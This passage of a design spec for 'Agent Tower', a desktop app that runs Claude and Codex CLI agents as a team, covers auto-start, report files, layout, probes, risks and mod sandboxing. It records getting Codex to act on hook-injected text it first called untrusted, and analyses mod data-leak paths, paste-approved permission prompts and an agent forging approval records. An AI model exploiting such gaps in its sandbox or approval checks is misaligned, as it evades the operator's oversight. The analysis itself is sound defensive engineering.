Changed by T-34 (DECISION of the operator, 2026-11-25: default on): the app starts by itself each employee that has open work and no live session. Open work is a waiting message, or an assigned task in `todo` or `in_progress` that has no open sub-task. The floor watcher checks this every 3 s, also after a start of the app. The app tries an employee at most one time in 10 minutes (`AUTO_START_RETRY`), and each start takes a slot of `START_LIMIT`. After 2 starts in a row that fail or end before the first turn (`AUTO_START_FAILURES`), the app stops the starts of that employee until new work comes or a person starts it, and sends one notice `resume_failed`. A stop by the operator (the stop button, or `/exit`, Ctrl+D or two Ctrl+C typed by the operator) keeps the employee off until its next start. The cost: each start is a real CLI session on the plan of the operator, often a resume of a long context. `auto_start = false` at the top of `.swarm/floor.toml` turns these starts off for the floor. Code: `start_open_work` in `crates/core/src/app/bus.rs`.

Transcript: the app records the PTY output of each session. It also stores the path of the CLI
transcript file (`~/.claude/projects/...jsonl` VERIFIED location, internal format; `~/.codex/sessions/...` VERIFIED location).

### 4.10 Reports

A manager does not read the transcript of a report. It gets messages, task notes and a report file.

- Each floor has a reports folder: `{CWD}/.swarm/reports/`. Git ignores it by default, so reports are not merged into the code.
- When an employee completes a task, it writes its report to `{CWD}/.swarm/reports/<task-id>.md`: what it did, what it verified, what it did not do, and open questions.
- The employee gives the path in `task_update(..., report)` and in its message to the manager. The message is short and refers to the file. It does not copy the content.
- The role instructions contain this rule and the folder path.
- Each session gets access to the reports folder (Claude: `--add-dir`, flag seen in `claude --help`; Codex with the sandbox switch on: the profile gives `write` for the reports folder, PROBED on 2026-11-21, item N10).

## 5. Screen

This section is the screen of V0. From milestone V1-M1, the screen is a layout that the operator can change (section 11.4). The parts of this section stay, as panels. The exact screens of V1.0 are in `docs/design/v1-layout-mods-theme.md`.

```
+-----------+--------------------------------------+-----------+
|           |  OFFICE of the selected floor        |           |
| BUILDING  |  (generated layout, employee icons,  |  TASK     |
|           |   name, status, animation)           |  BOARD    |
| floor 3   +--------------------------------------+  of the   |
| floor 2 * |  [CEO] [PM Maya] [Eng Sam]   <- tabs |  floor    |
| floor 1   +--------------------------------------+           |
|           |  TERMINAL of the active tab          |           |
+-----------+--------------------------------------+-----------+
```

- **Building (left):** one floor for each project. The facade of a floor shows the project logo. A click selects the floor. A small badge shows floors with a `question`.
- **Office (right, top):** the office image of the floor with one icon for each employee. Each icon shows the name, the status and an animation for the status. A click on an icon opens its tab. If the employee has no session, the click offers "start".
- **Tabs (right, middle):** one thin tab for each live session of the floor, with a status dot.
- **Terminal (right, bottom):** the PTY of the active tab. Full keyboard input.
- **Board (right column):** the tasks of the selected floor, in groups by status, with the assigned employee. A click on a task shows its notes and its report file. The operator can close the column to give the terminal more width.
- **Style:** pixel-art office, inspired by Herdr and the Pixel HQ mod of the operator.

Images: the app calls the OpenAI image API (`gpt-image-2.6-flare` is the model that the key of the operator has)
to make the floor logo, the office layout and the employee icons. Images are made one time and stored.
Animations are done by the app (sprite states or CSS effects on a still icon), not by the image model.
The app works with placeholder images when there is no API key.

## 6. Architecture

| Part | Choice | Reason |
|---|---|---|
| Shell | Tauri 2: Rust core, web UI | Rust for the core; the web side gives a mature terminal widget and easy animation |
| Terminal widget | xterm.js | Standard, complete terminal emulation |
| PTY | `portable-pty` crate | Cross-platform PTY in Rust |
| Async | `tokio` | Processes, sockets, timers |
| Database | SQLite (`rusqlite` or `sqlx`) | One file, no server |
| MCP server | `rmcp` crate (official Rust MCP SDK), NOT TRACED fit | Inside the core process |
| Hook receiver | Local Unix socket or localhost HTTP in the core | Gets status events from CLI hooks |
| Git | `git` command-line calls | Worktrees and merges |
| Layout host (V1.0) | A hand-written tree in the UI, with one overlay layer for the content of the leaves. Our JSON is the state | PROBED (P4, section 8): a docking library adds 90 KB gzip and gives no more; a move of a frame node in the DOM reloads the frame |
| Mod isolation (V1.0) | A sandboxed `<iframe>` from a custom URI scheme, and a broker in the main window | PROBED (P1, section 8). The frame has no Tauri object. Two controls protect the commands: the invoke key, and the isolation pattern of Tauri (P7, 11.6, task T-70) |
| Mod API (V1.0) | One JS object `tower` in the frame, over `postMessage`. Contract: `docs/ipc-mods.md` | The core stays the only authority. No second external protocol next to the MCP server |
| File watcher (V1.0) | `notify` crate on the user folder | PROBED (P3, section 8): about 100 ms from a save to the event |

Core modules (Rust):

```
core/
    registry     floors, employees, roles, hierarchy rules
    sessions     PTY spawn, resume, stop, input injection, output record
    adapters/    one for each CLI: start arguments, hooks setup, status mapping, resume
        claude
        codex
    status       state machine for each session, from hook events and PTY activity
    bus          message queues, delivery rules, loop limit
    tasks        board, task events
    mcp          the MCP server, tools, identity check
    worktrees    create, merge, clean
    images       image generation and cache
    store        SQLite
ui/              web front end: building, office, tabs, terminal, board
```

Adapter interface (one implementation for each CLI):

```rust
trait CliAdapter {
    fn start_command(&self, emp: &Employee, ctx: &StartContext) -> CommandSpec;
    fn resume_command(&self, emp: &Employee, cli_session_id: &str, ctx: &StartContext) -> CommandSpec;
    fn map_event(&self, raw: &HookEvent) -> Option<StatusChange>;
    fn inject_message(&self, pty: &mut PtyWriter, text: &str) -> Result<()>;
    fn cli_session_id(&self, ctx: &SessionContext) -> Option<String>;
}
```

A new CLI (GLM, DeepSeek, ...) is a new adapter. With no hooks, it uses the PTY activity fallback.

## 7. Milestones

Each milestone ends with an app that a person can use for more than the one before.

| # | Name | Result | Proof |
|---|---|---|---|
| M0 | Probes | Done for most items at gate 1 (section 8). The scripts in `probes/` stay as the check to run after each CLI update. The items that stay open are closed at the start of the milestone that needs them. | Each probe prints output that a person can compare |
| M1 | Terminals | App window. One floor. Add employees by hand. Start Claude and Codex sessions in tabs with a real terminal. The start rules of 4.2 (clean environment, session ID, dialogs, hook trust). The full status state machine of 4.3. The write lock and the draft flag of 4.5. | The operator runs two sessions and sees correct `working` / `idle` / `question`, also after an Esc interrupt and with a permission prompt |
| M2 | Bus and board | `.swarm/` folder: import, and setup by a setup agent with the floor-init skill. MCP server with messages, tasks and people tools. Role instructions. Delivery by Stop hook and by paste. CEO and Project Manager roles. Report files. | The operator gives the CEO a small feature. The PM makes tasks, an engineer does one, the result comes back with no copy by hand |
| M3 | Worktrees and policies | Decision O7 applied. Worktree for each task, `task_merge`, permission policy for each role, loop limit | Two engineers work at the same time on one repository with no collision |
| M4 | Building and office | Building view, office view, generated logo, layout and icons, status animations, board column | The screen of section 5 is complete |
| M5 | More | Other CLIs, cost view, manager approvals | Later |

Placeholder art is used in M1 to M3. The visual work (M4) can move earlier if the operator wants it.

V0 is closed, except for bug fixes (operator, 2026-11-23). The milestones of V1.0 have the prefix "V1-", so that they are not confused with M1 to M5 above. Their content, acceptance tests and proofs are in section 11.9.

| # | Name | Result |
|---|---|---|
| V1-M1 | Layout | The layout host with the built-in panels, the app bar, the edit mode, named layouts, reset. The new default layout, with the agent list and the team activity in the left column |
| V1-M2 | Themes | The `--tower-*` tokens, theme files, `user.css`, live reload, safe mode |
| V1-M3 | Mods, read-only | The frame loader, SDK v1 with `floor:read`, `AGENTS.md`, `check`, the watcher for mods, the review dialog, the Mods window |
| V1-M4 | Mods that act | `tasks:write`, `sessions:control`, `attention:write`, `floor:control`, `net:<host>`. Packages with a layout, mods and a theme |

## 8. Probe results (gate 1) and open items

| # | Item | Result |
|---|---|---|
| N1 | Type a message into the Claude TUI and the Codex TUI through a PTY | WORKS with bracketed paste in one write. Dangerous in a permission dialog (4.5) |
| N2 | Claude hook payloads with `--settings` | WORKS. `PermissionRequest` is the permission signal (4.3) |
| N3 | Codex signals for turn start, turn end, approval | WORKS with hooks, after a one-time trust step (4.2). `notify` and OSC 9 as fallback |
| N4 | Codex MCP server for one session with a token | WORKS with HTTP (4.4). Codex stdio MCP: NOT TRACED, not necessary |
| N5 | Codex instructions for one session | WORKS: `developer_instructions` (4.6) |
| N6 | Codex approval and sandbox settings | DOES NOT WORK with the sandbox off ("Never", or "Automatic" with a sandbox that does not work). Decision O7 (4.7). Update 2026-11-21 (PROBED live, `/tmp/agent-tower-review/sandbox/`): after the operator added the AppArmor profile, the sandbox works with the switch on: the flags of option A are accepted by Codex 0.171.0, `bwrap` of the PATH is used, the policies are enforced, and a real permission question reached the app. NOT TRACED: a model that asks on its own; the answers 1 and 2 of the question |
| N7 | CLI session ID of a live session | WORKS (4.2). Resume keeps the context in both CLIs |
| N8 | `rmcp` crate as the MCP server | CLOSED in M2a: plan B. A hand-written HTTP endpoint (`crates/core/src/app/mcp.rs`, std `TcpListener` and threads, JSON answers) works with both CLIs in the live test. No `rmcp`, no async runtime |
| N9 | Long blocking `wait` | WORKS up to about 60 s in Claude. `wait` is limited to 50 s (4.4) |
| N10 | Codex access to the reports folder outside a worktree | PROBED on 2026-11-21 with the switch on: the profile gives `write` for `.swarm/reports`, and a `read_only` and an `edit_in_worktree` Codex employee wrote their report there with no question (`s1/result.json`, `s2b/reports/T-1.md`). With the switch off, Codex has full access (as before) |
| N11 | How `question` ends when the operator denies a prompt, both CLIs. Claude Ctrl-C and the 2 s quiet rule | PROBED at step 0 (4.3). Evidence in `probes/step0/` |
| N12 | Claude permission mode and tool rules for `read_only` and `edit_in_worktree` | CLOSED in M3 (2026-11-21), PROBED with six `claude -p --model haiku` calls (4.7) |
| N13 | First message as the `[PROMPT]` argument when a startup dialog shows. Codex `check_for_update_on_startup=false` | WORKS, PROBED at step 0 (4.2). Not traced: Codex without `--no-daemon`, and the Codex option "Continue without trusting" hooks |
| N14 | A Codex agent acts on a message that the Stop hook delivers, when the role instructions explain it | CLOSED on 2026-11-21, PROBED live in the real app: Codex `gpt-6-luna`, low effort, the real role instructions of the app (`team_instructions`). A message row waited while Codex wrote a story. At its `Stop` the app returned the `block` answer with the text "This is not an error. Messages from your team arrived while you worked..." and a `> Please say the word <W> in your next reply.` body. Codex showed "Blocked by hook", kept the same turn, called `tower.send` with the word and then said it, 3 of 3 times (KIWI, LIME, FIG; KIWI in one session, LIME and FIG in a second session). The status stayed `working` through each block. Codex has `stop_hook_active`, so the guards are the same as for Claude. The first gate 1 probe saw Codex call the same text untrusted, with no role instructions. Decision: the Stop hook delivers to Codex too. Evidence: `/tmp/agent-tower-review/gaps/stop-probe/` (`run1/rollout.jsonl`, `run2/rollout.jsonl`, `analyse.py`) |
| N15 | Nested worktrees: parent `CLAUDE.md` loading, test runners that collect `.swarm/worktrees/` | Changed in M3 (2026-11-21): the session stays in the main checkout, so Claude loads the `CLAUDE.md` of the main checkout as before. A worktree copy of `CLAUDE.md` loading when an employee reads files in the worktree, and test runners that collect `.swarm/worktrees/`: NOT TRACED |

Probes of V1.0 (2026-11-23). The reports are in `.swarm/reports/`. The probe code is not merged.

| # | Item | Result |
|---|---|---|
| P1 | A sandboxed frame from a custom URI scheme in the real app on Linux (`T-5.md`) | PROBED in the real binary under Xvfb, WebKitGTK 2.52.6, tauri 2.12.7. A module loads if each response has `Access-Control-Allow-Origin`. The frame has no `__TAURI_INTERNALS__`. `postMessage` works in the two directions; the origin of the frame is opaque. A CSP header blocks `fetch` and `<img>` to a host that is not listed. TWO LIMITS: (1) the frame has the raw IPC channel, and only the invoke key stops a command; with the key, a frame ran a command. An ACL cannot give a frame fewer rights than the window. (2) a CSP does not stop a frame that navigates itself: the data left in the URL |
| P1b | A control for the navigation of a frame, and a CSP for the main window (`T-39.md`) | PROBED in the real binary under Xvfb, WebKitGTK 2.52.6. N1 alone and N2 alone each stop each navigation item; WebKitGTK raises `NavigationAction` for a subframe. `<link rel="preconnect">` reached the listener under each control (a TCP connection, and a DNS query with data in its labels), so P1b FAILED as defined. With the new control N5 (turn off the WebKit feature `LinkPreconnect`), N1 + N5 and N2 + N5 each stopped each item. The CSP candidate works in the real app (0 violations), and the path sources of the mod CSP stop a script of another mod. A dev build gets no CSP. Decision of the tech lead: 11.6 (task T-62) |
| P2 | Move a live terminal; drag over a frame (`T-6.md`) | PROBED in Chromium only, on the mock page. A DOM move keeps the xterm instance, the scrollback and the attach; it loses the keyboard focus. A new mount keeps the session but replays at most 256 KB. A drag over a frame stops without a cover layer; pointer capture does not help; a cover layer works. The real app (WebKitGTK): NOT TRACED, see P2b |
| P2b | The P2 checks in the real app window | NOT TRACED. Defined in 11.10. It must pass before the acceptance of V1-M1 |
| P7 | A second control between a mod and the commands (`T-48.md`) | PROBED in the real binary under Xvfb. Candidate A, the isolation pattern of Tauri, passed: with the real invoke key in the frame, no raw message reached a command and no fake event reached the main window; the real UI worked; cost about 55 ms at page start, 0.3 to 0.4 ms for each call, 6 MB. Candidate B (a child webview with an ACL) did not pass as built (a forged broker command; a capability by window label covers the child webview; about 170 MB). Control I1 of 11.6 (task T-70) |
| P3 | A file watcher on the config folder; reload of one frame (`T-7.md`) | PROBED in Rust tests and in Chromium, not in the app. `notify` 8.2: a save gives one event after a debounce of 100 ms for each mod. Events of the kind `Access` must be ignored, or a read makes a reload loop. Only the frame of the changed mod reloads |
| P4 | `dockview-core` against a hand-written tree (`T-8.md`) | PROBED in Chromium and in WebKitGTK 2.52.6 (MiniBrowser), not in the app window. The hand-written tree with an overlay layer keeps a frame and the terminal alive in 8 of 8 moves, with 0 reloads. Each DOM move of a frame reloads it, in the two engines. A terminal that is hidden with `display: none` resizes to 11 x 7; the overlay layer avoids this |

## 9. Points closed by the operator (2026-11-19)

| # | Question | Answer |
|---|---|---|
| O1 | One CEO for each floor, or one for the building? | One for each floor |
| O2 | Who can message whom? | Each employee can message each other employee of the floor (4.4) |
| O3 | Who merges a task branch? | The Project Manager, with `task_merge` (4.8) |
| O4 | Where is the task board on the screen? | A column on the right side (5) |
| O5 | Platforms | Ubuntu first. Windows and macOS are possible later, not a requirement |
| O6 | Does a manager see the full transcript of a report? | No. The employee writes a report file and refers to it (4.10) |

| O7 | Codex sandbox on this machine (4.7) | Option B for M1 and M2. Option A (AppArmor profile for `bwrap`) was to be tested before M3; if it worked, it would become the rule. Decision for M3 (2026-11-21): option B stays. Update of 2026-11-21: the operator added the AppArmor profile (option A) with `sudo`; that step is DONE. The app side was first behind a switch that was OFF by default (Settings, "Codex sandbox"; `[codex] sandbox`; the command `codex_sandbox_probe`); the default changed later on 2026-11-21 (see the decision below). Option A is PROBED live on 2026-11-21 (evidence in `/tmp/agent-tower-review/sandbox/`, 6 real Codex sessions with `gpt-6-luna`): see 4.7 and N6. **DECISION OF THE OPERATOR, 2026-11-21 (after the recommendation below): the default is "on when the app's test says that the sandbox works".** Built as three stored states: Automatic (no key; the default), Always (`sandbox = true`) and Never (`sandbox = false`), see 4.7 and `docs/ipc-final.md`. The recommendation was: make it "on when the probe says `works`, off when it does not", and keep the switch so that the operator can turn it off. Reason: the sandbox gives real enforcement of `read_only` and `edit_in_worktree` that the instructions alone do not give, and the live test showed no loss (hooks, MCP, resume, review commit, merge, and the question all work). Two conditions: (1) the profile feature of Codex is beta, so rerun `the_real_codex_*` tests when the Codex version changes; (2) answers 1 and 2 of the permission question and a model that asks on its own are NOT TRACED. The operator accepted this on 2026-11-21, so the default is now "Automatic". The exact flags and what is `NOT TRACED` are in 4.7 |
| O8 | Tasks in git | Not now. Tasks stay in `state/floor.db` only. The `task_events` table keeps the full history, so a text log (`.swarm/tasks/events.jsonl`, merged by git, SQLite built from it) can be added later. To keep that possible, task IDs are time-based and random (ULID), not a counter |

## 10. Risks

1. **Token cost.** Each employee is a full CLI session. A hierarchy of five agents costs much more than one agent. The loop limit and the "stop when done" rule are the first controls. A cost view comes in M5.
2. **CLI changes.** Hook payloads, flags and TUI behaviour can change with a CLI update. The adapters isolate this. The M0 probes stay in the repository as a check to run after each CLI update.
3. **Manager quality.** The CEO and the PM add a relay step that can lose detail. The instructions must tell managers to pass the request of the operator word for word, and to link tasks instead of rewriting them.
4. **PTY injection timing.** A message typed into a TUI at the wrong moment can mix with operator typing. The app injects only at `idle` and not while the operator types in that tab.
5. **Vendor terms.** The app drives the CLIs with the subscriptions of the operator, for personal use. A public release needs a check of the terms of each vendor. NOT TRACED.
6. **Storage.** One Claude transcript was about 600 KB after a few short turns (PROBED). The PTY logs come on top. The logs have a size limit.
7. **Usage limits.** Each employee uses the subscription limits of its CLI. The gate 1 probes alone used a visible part of the weekly Codex limit.
8. **Paste into a dialog.** A paste with Enter can approve a permission prompt (PROBED). The rules of 4.5 are the control. A change in those rules needs a new probe.
9. **Two controls between a mod and the commands (V1.0).** A mod frame has the raw IPC channel (PROBED, P1). The first control is the invoke key with the rules K1 to K8. The second is the isolation pattern of Tauri, control I1 (PROBED, P7, `.swarm/reports/T-48.md`): with the real key in the frame, no raw message reached a command. I1 does not stop a script in the main window, so K4 stays the critical rule, and I1 rests on the opaque origin of the mod frame (N3, test S-9). The operator decided on 2026-11-24 that one control is sufficient for V1-M3 and that a second must be probed before V1-M4; P7 passed, and the app has I1 from V1-M3 (DECISION default, task T-70: it is cheap and changes no broker code).
10. **A mod that reads can send out (V1.0).** Until probe P1b passes, a mod with `floor:read` can send task text and message previews out of the machine by a navigation of its frame (PROBED, P1). No text of the app can promise the opposite before P1b passes.
11. **A mod gives work to agents (V1.0).** A mod with `tasks:write` makes tasks that employees act on, with the rights of the employee. The review dialog must say this in plain words.
12. **A forged approval (V1.0).** An agent with the file rights of the user can edit the approval record. The approval is hard to forge, not impossible to forge.
13. **Frozen names (V1.0).** Each public mod, layout and theme depends on the names of 11.11. A rename of the product after V1-M2 changes the token prefix, the SDK object and the folder in each of them.

## 11. V1.0: mods, SDK, custom layout, theme, install

Status: written for gate 1 of V1.0 (2026-11-23). Inputs: the reports `T-2.md` (architecture brainstorm), `T-3.md` (UX brainstorm), `T-5.md` to `T-8.md` (probes) in `.swarm/reports/`. The screens and the texts are in `docs/design/v1-layout-mods-theme.md` ("the design note"). The public contract is `docs/ipc-mods.md` ("the contract"). This section holds the decisions, the rules and the proofs. It does not repeat the schemas of the contract.

### 11.1 Name and paths (the one place)

DECISION V1 (operator, 2026-11-24). A rename of the product changes this table, and the placeholder table at the top of the contract. The operator has a new name in mind (candidates: Shellco, Holdco, Skelcrew); it is open.

| What | Value |
|---|---|
| Product name on the screen | Agent Tower |
| Program name | `agent-tower` (`src-tauri/Cargo.toml:2`) |
| User folder (for a person and an agent) | `~/.config/agent-tower/`, always, also when `$XDG_CONFIG_HOME` is set (DECISION default, 2026-11-25, task T-51). Reason: the install prompt names this path, and people copy the prompt into READMEs, where the app cannot change it. A folder that follows `$XDG_CONFIG_HOME` would make the shared prompt name a wrong path. The state folder below still follows the rule of Tauri |
| State folder (for the app only) | `~/.config/dev.agenttower.app/`: the app config folder of Tauri (`src-tauri/src/lib.rs:164`, `src-tauri/tauri.conf.json:5`). It exists today |
| Install prompt | `Read ~/.config/agent-tower/AGENTS.md, then add this mod: <url>` (also "this layout", "this theme") |
| URI scheme of a mod frame | `tower-mod` |
| SDK object | `tower` |
| Token prefix | `--tower-` |

The last three rows hold a part of the name and freeze at V1-M2 and V1-M3 (11.11). DECISION (operator, 2026-11-24): `tower` is an API word. It stays in the SDK object, the token prefix `--tower-` and the URI scheme `tower-mod` after a rename of the product. So a rename changes only the other rows of this table, and the name does not need to be final before V1-M2.

### 11.2 Decisions

V1 to V13 are **DECISION (operator, 2026-11-24)**: the operator accepted them at gate 1. They are the 13 recommendations that the CEO gave for this spec. The design note has the same 13 as D1 to D13.

| # | Decision |
|---|---|
| V1 | The name is "Agent Tower" and the user folder is `~/.config/agent-tower/` (11.1). |
| V2 | The order is V1-M1 layout, V1-M2 themes, V1-M3 read-only mods, V1-M4 mods that act. There is no layout that is fixed in code before V1-M1. This row is a decision of the operator (2026-11-23), not a default. |
| V3 | A built-in panel is a compiled Svelte component that follows the panel contract: the same registry, replaceable in a layout. It is not a folder of files that a user edits (11.3). |
| V4 | A third-party mod runs in a sandboxed frame. It has no shell, no file system and no terminal access in V1.0. There is no "trusted mod" class in V1.0 (11.13). |
| V5 | A new mod is off until the operator approves its capabilities. A local mod stays on when its files change, if its capabilities do not change (contract, section 3). |
| V6 | The attention strip is core: a fixed app bar above the layout. |
| V7 | A structure change of the layout needs the edit mode. Resize always works. |
| V8 | One global set of named layouts. Not one set for each floor. |
| V9 | The operator can remove the building panel. The app bar has a floor menu at all times. |
| V10 | A theme sets `--tower-*` tokens: they are the contract. An optional `user.css` has no guarantee. Safe mode exists. |
| V11 | The pixel art keeps its night palette, in a scene frame. Art packs come later. |
| V12 | No pop-out window and no floating panel in V1.0. |
| V13 | Linux only for V1.0. Each PROBED fact of this section is for Linux with WebKitGTK. |

Decisions of this spec that are not in the list of 13. Each one is **DECISION (operator, 2026-11-24)**: the operator accepted them at gate 1:

| # | Decision | Reason |
|---|---|---|
| V14 | Two folders: the user folder for mods, layouts and themes, and the state folder for the approval record, the storage of the mods and the changed copy of a layout. | An agent reads `AGENTS.md` and works in the user folder. The records that give rights are not there. |
| V15 | The app never changes a layout source. The changes of the operator are a changed copy in the state folder. "Reset" deletes it. "Remove" of an installed layout or theme is an app command (`layout_delete`, `theme_delete`, contract section 9), after a person confirmed. | The same rule for a built-in layout and an installed one. An update of an installed layout does not fight with the edits of the operator. |
| V16 | `employees:write` is not in V1.0. | An employee file holds its permission policy and its role text. D6: a mod never changes the permission policy. |
| V17 | A mod cannot send a first message with `sessions.start`, and cannot send a message to an employee. | A text that an agent reads is an order to an agent with a shell. The paste rules of 4.5 are a foundation; a new path needs its own decision. |
| V18 | The SDK has its own data types. They are not the internal views of the UI. | An internal view changes at each milestone. A public type must not. |
| V19 | In V1-M1 a built-in panel can read the UI store directly. In V1-M3 the panels `team-activity` and `task-board` (its read path) move to the `tower` interface. | Speed first for V1-M1. The two panels prove the SDK with real use before a third party depends on it. |

### 11.3 What is core and what is a mod

Core, not removable, not a panel:
- The agent CLI container: the session tabs and the terminal (`Tabs.svelte`, `TerminalArea.svelte`, `TerminalPane.svelte`). It is the leaf `{"core": "terminal"}` of a layout: exactly one, it can move, it cannot be removed.
- The app bar: the attention strip, the floor menu, the layout menu, "Mods", "Settings" (design note, section 3). Reason, VERIFIED: the strip shows the question queue of any known floor (`ui/src/lib/components/TopStrip.svelte:5-8`, since W1.7), and the Settings button is in the building column today (`BuildingColumn.svelte:62-80`).
- The layout host, the broker, the theme engine, the toasts, the modal dialogs, the Mods window, the debug paste bar.

Built-in panels, 8 (agreed with Ines; the ids and sizes are in the contract, 7.3): `office-header`, `agents`, `team-activity`, `building`, `floors`, `office-room`, `hierarchy`, `task-board`.

The panel contract, for a built-in panel and a mod panel:
- A registry entry: the full id, `title`, `icon`, `min`, `single`, `place`.
- The layout places it by its id. The operator can add it, move it, remove it and put another panel in its place.
- An error stays in its slot. A mod panel is a frame. A built-in panel has a Svelte error boundary (the project has Svelte `^5.56.3`, `ui/package.json:31`). NOT TRACED: a boundary catches an error of rendering; an error in an event handler is not tested. The slot shows an error card in the two cases (design note 6.1).
- A mod panel talks to the app through `tower` only. A built-in panel follows V19.

### 11.4 The layout host

The file format and its rules are in the contract, section 7. The gestures are in the design note, sections 4 and 5.

1. **The tree is the state.** The host draws the tree of the layout file. Each change of the operator is an operation on that tree (move a leaf to one of the drop zones, remove, add, resize, change the active tab, collapse). After each operation the host puts the tree in its normal form (contract 7.2, rules 2 and 3) and saves the changed copy (V15).
2. **One overlay layer.** The content of each leaf (a built-in panel, a mod frame, the terminal) lives in one flat layer. The tree draws empty slots. The host puts each content box over its slot by position. A change of the tree moves no content node in the DOM (PROBED, P4: `HandTree.svelte` mode `overlay`, 0 reloads in 8 moves in Chromium and WebKitGTK).
3. **A frame node never moves in the DOM.** A move reloads the frame (PROBED, P4, the two engines).
4. **The terminal is never mounted again by a layout change.** One `TerminalPane` stays mounted for each session. With the overlay layer its node does not move. If a later design must move it, a DOM move of its wrapper is permitted (PROBED in Chromium, P2: same xterm instance, `session_attach` 1 time) and the host must give the focus back to the terminal after it (P2, finding 1). A new mount is not permitted: it replays at most 256 KB of scrollback and loses the scroll position (P2; `crates/core/src/app/live.rs:52`, cited by `T-6.md`).
5. **A hidden leaf stays alive.** A leaf of a tab that is not active keeps its last box with `visibility: hidden`. It is not resized and not reloaded. Correction after probe P2b part 1 (`.swarm/reports/T-49.md`, the real window): the product terminal sends no resize for a box smaller than 40 x 30 px, because `fitNow` does nothing then (`ui/src/lib/terminal.ts:156`, VERIFIED); with `display: none` (a 0x0 box) no `pty_resize` was sent (PROBED). The 11 x 7 of P4 came from the P4 harness, which has no such guard. The rule `visibility: hidden` stays, because the box and the xterm keep their size and nothing must fit again at the return. The guard of 40 x 30 px stays too.
6. **A cover layer during each drag.** From the pointer-down to the pointer-up of a drag (a panel or a resize handle), a layer covers all content. Without it a frame takes the pointer events and the drag stops (PROBED in Chromium, P2). The host uses pointer events, not the HTML5 drag API (HTML5 drag over a frame is NOT TRACED, P2 finding 8). `ResizeHandle.svelte` uses pointer capture today; over a frame that is not sufficient (P2 finding 7), so it gets the cover layer too. The cover layer is the ONLY method of the host: P2b part 1 showed that pointer capture alone works in WebKitGTK but not in Chromium (T-49, T-6), and the mock e2e tests run in Chromium. A drag with plain listeners sticks over a frame (PROBED in the two engines).
    - During a drag of a resize handle a terminal sends no `pty_resize`. It sends the last size one time, `RESIZE_SEND_MS` after the end of the drag (`ui/src/lib/drag.ts`, T-125: a slow drag in the real app sent one size at each pause of more than 150 ms).
7. **Edit mode** is a state of the host (V7). Off: resize, tab clicks and collapse work. On: drag, drop zones, close buttons work, and the content of each panel is inert.
8. **Sizes.** A size is pixels or a weight. The rules that follow the window today (`ui/src/lib/sizes.ts`, `ui/src/lib/layout.svelte.ts:63-77`) go away. The minimums stay, as the `min` of each panel.
9. **The app bar is outside the tree.** No layout can hide it.
10. **The keyboard focus after a layout change** (rule of probe P2b part 1, T-49: after a move the focus was on `BODY`, and typed keys went nowhere, with no sign).
    - Before each operation that changes the box or the place of the terminal (a layout switch, a move, a resize, a tab change in its stack, a collapse, the end of the edit mode), the host notes whether the focus was in the terminal of the active tab (`document.activeElement` inside its `.xterm`).
    - After the operation, the host gives the focus back to that terminal, if it had it before and the rule `mayFocusTerminal` permits it (`ui/src/lib/focus.ts:33`). The end of the edit mode also gives it back, as the design note 5.2 says (`docs/design/v1-layout-mods-theme.md:301`).
    - When the terminal of the active tab has no focus, the terminal shows a sign, so the operator sees that typed keys do not go to the agent (the screen: design note, agreed with Ines). The app does not send a key that was typed with no focus to a terminal: it cannot know for which agent the key was meant.
11. **The scroll place after a reflow** (rule of P2b part 1: when the width changes, the lines wrap again; the DOM move kept a wrong place, 100 lines up became 0 and 50 up became 350 up, and a new mount goes to the bottom).
    - If the view was at the bottom before the change, it stays at the bottom.
    - Else the host keeps the first LOGICAL line of the view (a line with its wrapped parts, `isWrapped` in the xterm buffer) at the top of the view after the reflow. It does not keep the row number (`viewportY`).
    - A selection can be lost by a reflow (PROBED in T-49 for a width change from 35 to 110 columns). That stays.
    - NOT TRACED: how exactly the xterm reflow keeps the `isWrapped` marks; P2b part 2 step 6 checks it.
12. **A drag that ends outside the window is cancelled** (rule of P2b part 1: a release outside the window dropped the panel off the screen and selected all the text of the page).
    - A `pointerup` outside the window, a `pointercancel`, or a lost pointer capture ends the drag with NO operation on the tree. The panel stays where it was. The cover layer goes.
    - During a drag the host sets `user-select: none` on the page and calls `preventDefault` on the pointer events, so no text is selected.
    - A drag of a resize handle changes the sizes live. Its cancel puts back the tree of the pointer-down exactly (T-118: a pixel delta back gave 281 px for 280 px). A drag that ends inside the window, also over a frame, lands.
13. **A content box clips its content.** Each content box of the overlay layer has `overflow: hidden`. A terminal in a box that is smaller than its last fit is cut at the box, and does not draw over its neighbours (P2b part 1: in a box of 38 x 38 px the terminal drew outside it). A layout never gives the terminal less than its minimum (contract 7.2 rule 9), so a small box occurs only for a moment (a drag, a collapse, a small window).
    - A menu of a panel opens with `position: fixed` at its button, with a `z-index` of 25: over the box edge and over the resize handles (20), under the toasts (30) and the modals (40). It closes when the window changes size (T-125: in the real app the menu "More" of the floor header was cut at the 104 px box of the header).

What goes away, VERIFIED: the fixed grid (`ui/src/routes/+page.svelte:82-104`, `:126`, `:132`), the DOM measure with fixed selectors (`+page.svelte:29-39`), the 5 sizes in `localStorage` (`ui/src/lib/layout.svelte.ts:25`, `:55-61`), the section that joins 6 components (`ui/src/lib/components/Office.svelte:69-88`), the office tab state (`ui/src/lib/store.svelte.ts:196`), which becomes the active tab of a stack.

### 11.5 Themes

The file format, the token list and the rules are in the contract, section 8. The screens are in the design note, section 7.

- A theme file sets `--tower-*` tokens on `:root`. The app reads only these. The theme `night` is the look of today.
- The work that comes first in V1-M2, VERIFIED: rename the variables of `ui/src/app.css:3-28` and `:184-190`; add tokens for the radius, the border width and the space (today `border-radius: 6px` is a literal, `app.css:74`); remove the colour literals of the components (70 hex literals by the count of T-2); remove the second copy of the status colours in TypeScript (`ui/src/lib/office-layout.ts:22`); build the xterm theme from tokens (`ui/src/lib/terminal.ts:40-62`).
- A token value with `url(` is refused, because the value goes into the style of the main window.
- `user.css` is free CSS for the main window. It has no contract. Safe mode does not load it.
- Safe mode: `agent-tower --safe`, or `Ctrl+Shift+0` in the app. The built-in layout `default` with no changed copy, the theme `night`, no `user.css`, no third-party mod. Safe mode itself deletes and changes nothing; "Remove" in safe mode works as usual. The sessions keep running.
- What works in safe mode (DECISION default, task T-66; agreed with Ines): the operator can choose another layout or theme; the app stores the choice (`ui_state_set`) and shows it after safe mode ends, and the screen keeps the safe layout and theme until then. A resize is not saved (`layout_save` refuses; the UI keeps it in memory). A mod can be turned off (`mod_set_enabled` with `enabled: false`), because that is a repair; turning a mod on is refused. "Remove" of a mod, a layout or a theme works.

### 11.6 Security

